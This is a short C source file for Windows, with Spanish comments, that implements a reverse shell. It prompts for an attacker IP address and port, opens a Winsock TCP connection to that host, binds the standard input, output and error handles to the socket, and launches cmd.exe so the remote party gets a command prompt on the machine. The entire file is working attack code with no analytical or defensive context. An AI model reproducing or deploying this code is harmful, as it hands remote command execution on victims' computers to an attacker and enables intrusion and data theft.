#include <stdio.h>
#include <winsock2.h>
#pragma comment(lib, "w2_32")

WSADATA socketdata;
struct sockaddr_in attackerAddress;
STARTUPINFO startupinfo;
PROCESS_INFORMATION process_info;

void set_attacket_ip(char ip[], size_t size) {
    puts("Introduce la ip a la que conectarse");
    fgets(ip, size, stdin);
}

int set_attacker_port() {
    int port;
    puts("Introduce el puerto al que conectarse");
    scanf("%d", &port);
    return port;
}

int inicialize_windows_sockets(WSADATA *socketdata) {
    int start_socket = WSAStartup(MAKEWORD(2,2), socketdata);
    return start_socket;
}

SOCKET build_socket(){
    SOCKET socket = WSASocket(AF_INET, SOCK_STREAM, IPPROTO_TCP, NULL, (unsigned int)NULL, (unsigned int)NULL);
    return socket;
}

void modify_addr_params(struct sockaddr_in *attackerAddress, int *attackerPort, char attackerIP[]) {
    attackerAddress->sin_port = htons(*attackerPort);
    attackerAddress->sin_family = AF_INET;
    attackerAddress->sin_addr.s_addr = inet_addr(attackerIP);
}

void duplicate_file_descriptors(STARTUPINFO *startupinfo, SOCKET *socket) {
    startupinfo->cb = sizeof(*startupinfo);
    startupinfo->dwFlags = STARTF_USESTDHANDLES;
    startupinfo->hStdInput = startupinfo->hStdOutput = startupinfo->hStdError = (HANDLE) *socket;
}

int main(int argc, char *argv[]){
    char attackerIP[50];
    set_attacket_ip(attackerIP, sizeof(attackerIP));
    int attackerPort = set_attacker_port();

    //Inicialización de la especificación Windows Sockets
    int start_socket = inicialize_windows_sockets(&socketdata);

    //Creación del socket
    SOCKET real_socket = build_socket();

    //Modificar struct de la dirección del atacante
    modify_addr_params(&attackerAddress, &attackerPort, attackerIP);

    //Establecer conexión con el host atacante
    WSAConnect(real_socket, (SOCKADDR *)&attackerAddress, sizeof(attackerAddress), NULL, NULL, NULL, NULL);

    //Limpiar la memoria de startupinfo, llenar de 0 y duplicar los descriptores de archivos
    memset(&startupinfo, 0, sizeof(startupinfo));
    duplicate_file_descriptors(&startupinfo, &real_socket);

    CreateProcess(NULL, "cmd.exe", NULL, NULL, TRUE, 0, NULL,NULL, &startupinfo, &process_info);
    exit(0);
}
